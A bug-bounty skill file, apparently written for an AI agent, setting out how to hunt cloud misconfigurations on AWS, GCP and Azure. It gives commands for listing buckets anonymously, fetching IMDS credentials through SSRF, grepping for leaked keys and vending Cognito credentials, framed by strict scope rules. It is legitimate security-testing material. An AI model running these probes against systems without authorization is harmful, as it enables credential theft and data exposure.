---
name: hunt-cloud-misconfig
description: 'Hunts cloud and infrastructure misconfiguration on AWS, GCP, and Azure — the
  exposed storage and compute that leaks data or credentials without authentication. Covers
  public S3 / GCS / Azure-blob buckets (anonymous list + object read, and public-write ACLs),
  EC2/GCP/Azure instance metadata (IMDS) reachable via SSRF, overly-permissive IAM and
  unauthenticated Cognito identity pools that vend STS credentials, leaked service-account JSON
  and AWS keys in JS bundles/.env, exposed dashboards (Kibana, Grafana, Prometheus,
  Elasticsearch, Jenkins, phpMyAdmin), open container registries, and public RDS/EBS snapshots
  and AMIs. Use when hunting cloud-native storage/compute misconfig, enumerating buckets, or
  validating a leaked cloud credential. Activates for *.s3.amazonaws.com, storage.googleapis.com,
  *.blob.core.windows.net, 169.254.169.254 IMDS, identityPoolId/guestRoleArn, and public snapshots.

  '
domain: cybersecurity
subdomain: web-application-security
tags:
- cloud-misconfig
- AWS
- GCP
- Azure
- S3
- IMDS
- IAM
- Cognito
- exposed-dashboards
- bug-bounty
- ATT&CK-T1190
- ATT&CK-T1530
- ATT&CK-T1552.005
- OWASP-A05
- CWE-284
version: 1.0.0
author: 'uphiago (recon-skills, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1190
- T1530
- T1552.005
owasp:
- A05:2021-Security-Misconfiguration
related_skills:
- hunt-ssrf
- hunt-firebase
- hunt-supabase
---
# Hunt: Cloud / Infrastructure Misconfiguration

## When to Use

Use this skill when the target runs on cloud infrastructure (AWS/GCP/Azure) and you want to find
the storage and compute that is exposed without authentication — public buckets that list and serve
objects, instance metadata reachable through an SSRF, IAM/Cognito policies broad enough to vend
credentials to anyone, leaked service-account keys, and management dashboards open to the internet.
These are among the highest-impact findings because a single misconfigured bucket or over-permissioned
role can expose an entire account's data.

Value is highest where the application is cloud-native SaaS with a large data footprint. Priority
targets:

- Object storage: S3 (`*.s3.amazonaws.com`), GCS (`storage.googleapis.com/<bucket>`), Azure Blob
  (`*.blob.core.windows.net`) — anonymous list and read, and public-write ACLs
- Instance metadata (IMDS) via an SSRF sink (hand the SSRF mechanics to hunt-ssrf)
- Unauthenticated Cognito identity pools / over-permissive `guestRoleArn` that returns STS creds
- Leaked AWS keys / GCP service-account JSON in JS bundles, `.env`, or public buckets
- Exposed dashboards: Kibana, Grafana, Prometheus, Elasticsearch, Jenkins, phpMyAdmin, `/server-status`
- Public RDS/EBS snapshots, public AMIs, and open container registries

**Authorization:** only test cloud assets that belong to the in-scope account per the written
engagement scope (bucket names can be ambiguous — confirm ownership before claiming a finding).
**Enumerate, do not exfiltrate.** Prove read access with a single benign object and prove write
access with one unique marker file you then delete — never bulk-download data, never modify or
delete real data even when permissions allow it.

## Prerequisites

- `awscli` (`--no-sign-request` for anonymous tests), `gsutil`/`gcloud`, and `az` for the three clouds.
- `curl` + `jq` for raw bucket/IMDS requests and JSON parsing.
- A bucket-name permutation wordlist (`target`, `target-prod`, `target-backup`, `target-assets`, `target-staging`).
- An SSRF primitive (from hunt-ssrf) if IMDS is only reachable server-side.
- An out-of-band listener for blind SSRF→IMDS confirmation.

## The Read/Write Proof (read first — non-negotiable)

**A 403 vs 200, a bucket that exists, or a policy that "looks broad" is not a finding. Proven
access to data or credentials is.** This is the grounding discipline: claim a cloud misconfig only
when you can show a real read, a confirmed write of a unique marker, or STS credentials with a
caller identity.

**NOT a finding:** a bucket that returns `AccessDenied` (it exists but is locked — that is correct);
a `guestRoleArn` printed in a page (public by design); IMDS "reachable" with no SSRF that actually
fetches it. **IS a finding:** the contents of a listed/read object; `aws sts get-caller-identity`
returning a role you reached anonymously plus at least one allowed action beyond the documented
minimum; an IMDS credential retrieved through a confirmed SSRF. Read-only PoC only.

## Workflow

### Step 1 — Enumerate object storage
```bash
# S3 — anonymous list, then permutate likely names
aws s3 ls s3://target-bucket-name --no-sign-request
for name in target target-backup target-assets target-prod target-staging target-dev; do
  curl -s -o /dev/null -w "$name: %{http_code}\n" "https://$name.s3.amazonaws.com/"
done
curl -s "https://target-bucket.s3.amazonaws.com/?max-keys=20"   # raw XML listing

# GCS
curl -s "https://storage.googleapis.com/target-bucket/"
gsutil ls gs://target-bucket            # if gcloud authed; else the curl above

# Azure Blob (container listing requires ?restype=container&comp=list)
curl -s "https://targetacct.blob.core.windows.net/CONTAINER?restype=container&comp=list"
```
`200` + an XML/JSON key listing = anonymous list. Then read **one** benign object to prove access.

### Step 2 — Test for public write (carefully)
Only with a unique marker, then delete it:
```bash
echo "hannibal-poc-$(date +%s)" > poc.txt
aws s3 cp poc.txt s3://target-bucket/poc-marker.txt --no-sign-request   # write test
aws s3 ls s3://target-bucket/poc-marker.txt --no-sign-request           # read-back proof
aws s3 rm s3://target-bucket/poc-marker.txt --no-sign-request           # clean up
```
A successful write-then-read-back of your unique marker is the write proof. Remove it immediately.

### Step 3 — Reach instance metadata (IMDS) via SSRF
IMDS is only reachable from inside the VPC, so SSRF is the bridge (full SSRF method in hunt-ssrf):
```bash
# AWS IMDSv1 (no auth) — via the SSRF sink, not directly
http://169.254.169.254/latest/meta-data/iam/security-credentials/           # role name
http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE-NAME  # the keys
# GCP needs Metadata-Flavor: Google ; Azure needs Metadata: true
```
Retrieved keys → `aws sts get-caller-identity` to confirm, then list (not exfiltrate) reachable resources.

### Step 4 — Harvest leaked credentials from front-end assets
Cloud keys and pool IDs frequently sit in JS bundles and config:
```bash
# AWS access keys, GCP SA JSON markers, Cognito pool IDs
grep -REn "AKIA[0-9A-Z]{16}|\"private_key\":|identityPoolId|guestRoleArn" ./js ./dist 2>/dev/null
grep -ErohE "identityPoolId['\"]?\s*[:=]\s*['\"]([a-z]{2}-[a-z]+-[0-9]+:[0-9a-f-]{36})['\"]" .
```

### Step 5 — Unauthenticated Cognito identity-pool credential vending
A public `identityPoolId` that allows unauth identities can hand anyone STS creds. If the attached
`guestRoleArn` is over-permissioned, that is a critical unauthenticated-access finding:
```bash
aws cognito-identity get-id --identity-pool-id "us-east-1:abcd1234-..." \
  --region us-east-1 --no-sign-request
aws cognito-identity get-credentials-for-identity \
  --identity-id "us-east-1:<returned-uuid>" --region us-east-1 --no-sign-request
# export the returned creds, then CONFIRM (do not exfiltrate):
aws sts get-caller-identity
aws s3 ls ; aws dynamodb list-tables ; aws secretsmanager list-secrets
```
The finding is only **High/Critical** if you capture at least one allowed action **beyond** the
documented minimum (`rum:PutRumEvents`); a pool that only allows the intended action is Informational.

### Step 6 — Exposed dashboards and managed-service surfaces
```bash
for path in /kibana /grafana /prometheus /_cat/indices /jenkins /phpMyAdmin \
            /.env /config.json /server-status /swagger-ui.html /actuator/env; do
  code=$(curl -sk -o /dev/null -w '%{http_code}' "https://$TARGET$path")
  [ "$code" = "200" ] && echo "[OPEN] $TARGET$path"
done
```
Also check public RDS/EBS **snapshots** and **AMIs** (shared with `all`) and open container
registries — a public snapshot is a full disk image of production.

### Step 7 — Confirm, scope-check, and chain
For each hit: confirm real access (the Read/Write Proof), confirm in-scope ownership, screenshot the
evidence. Then chain — leaked keys → IAM enumeration; SSRF + IMDSv1 → instance-role data read; a
stale CNAME to a deleted bucket → subdomain takeover.

## Detection & Bypass Reference

| Surface | Probe | Finding signal |
|---------|-------|----------------|
| S3 list | `aws s3 ls s3://b --no-sign-request` / `?max-keys=` | XML key listing returned |
| S3 write | `aws s3 cp marker --no-sign-request` then read-back | marker readable, then delete |
| GCS | `curl https://storage.googleapis.com/<bucket>/` | object listing / object body |
| Azure Blob | `?restype=container&comp=list` | `<EnumerationResults>` with blobs |
| IMDS (via SSRF) | `169.254.169.254/latest/meta-data/iam/...` | role name → credential JSON |
| Cognito unauth | `get-id` + `get-credentials-for-identity` | STS creds + non-trivial allowed action |
| Leaked keys | `grep AKIA[0-9A-Z]{16}` / SA `private_key` | live key (validate with `sts get-caller-identity`) |
| Public snapshot/AMI | `aws ec2 describe-snapshots --restorable-by-user-ids all` | snapshot shared with `all` |

Bucket-name permutations: `target`, `target-prod`, `target-staging`, `target-dev`, `target-backup`,
`target-assets`, `target-logs`, `target-media`, `target-uploads`, `target-cdn`, `target-data`.

## Validation Gate (before reporting)

Confirm all three — this is the grounding gate that separates a finding from a 403:

1. **What can the attacker do now?** Show a proven read (object contents), a confirmed write
   (unique marker read back), or STS credentials with `sts get-caller-identity` plus a real allowed
   action. "The bucket exists" / "the role ARN is public" is not enough.
2. **What does the victim lose?** Quantify: customer PII/data exposed, account credentials reachable,
   a production disk image (snapshot), or a path to cross-service escalation. Tie it to the data,
   not the config.
3. **Reproducible in 10 minutes from scratch?** The bucket/endpoint is still open, the anonymous
   request still succeeds, and a second tester reproduces the read from a clean session.

## Key Concepts

| Term | Definition |
|------|-----------|
| **IMDS** | Instance Metadata Service (`169.254.169.254`); serves instance-role credentials, IMDSv1 needs no auth |
| **Anonymous list/read** | A bucket policy/ACL that lets `--no-sign-request` enumerate keys or fetch objects |
| **Public-write ACL** | `PutObject`/`PutObjectAcl` granted to `AllUsers` — anyone can upload (defacement / malware host) |
| **Cognito identity pool** | AWS service that vends STS creds; an unauth pool + broad `guestRoleArn` = anonymous AWS access |
| **Public snapshot/AMI** | RDS/EBS snapshot or AMI shared with `all` — a restorable copy of production disks |

## Tools & Systems

- **awscli / gsutil / az** — anonymous and authenticated enumeration across the three clouds
- **curl + jq** — raw bucket listings, IMDS fetches, and JSON parsing
- **pacu / enumerate-iam** — automate IAM permission enumeration once you hold credentials
- **Burp Collaborator / interactsh** — OOB confirmation for blind SSRF→IMDS
- **LocalStack** — a safe local AWS to rehearse the read/write/credential flow before touching a target

## Common Pitfalls

- **Reporting a bucket that 403s.** Existence is not access — `AccessDenied` means it is locked correctly.
- **Calling a public `guestRoleArn`/`identityPoolId` a bug.** They are public by design; the IAM
  policy is the boundary — prove a non-trivial allowed action.
- **Bulk-downloading data.** Enumerate and prove with one object; mass exfiltration is out of scope
  and harmful.
- **Writing without cleanup.** A write PoC must use a unique marker you immediately delete.
- **Claiming IMDS "reachable" with no working SSRF.** IMDS is internal-only — you need a confirmed
  SSRF that actually fetches it.
- **Ambiguous bucket ownership.** Confirm the bucket belongs to the in-scope org before reporting.

## Related Skills & Chains

- **hunt-ssrf** — the bridge to IMDS: an SSRF that reaches `169.254.169.254` turns into instance-role
  credentials and internal-service reach; hand the SSRF confirmation discipline there.
- **hunt-firebase** — open Firebase RTDB rules (`/.json` read/write) are the Firebase analogue of a
  public bucket; check them on any Google-stack target.
- **hunt-supabase** — exposed Supabase anon keys / permissive RLS are the same class of
  unauthenticated-backend exposure on the Postgres/Supabase stack.
- Pairs with subdomain recon: a stale CNAME pointing at a deleted bucket is a takeover primitive, and
  leaked keys in a public bucket feed IAM-escalation enumeration.

---
*Adapted under MIT from the `recon-skills` project (github.com/uphiago/recon-skills),
re-authored into Hannibal's skill format. Methodology synthesized from public bug-bounty
disclosures; see the source repo for the full report citations.*
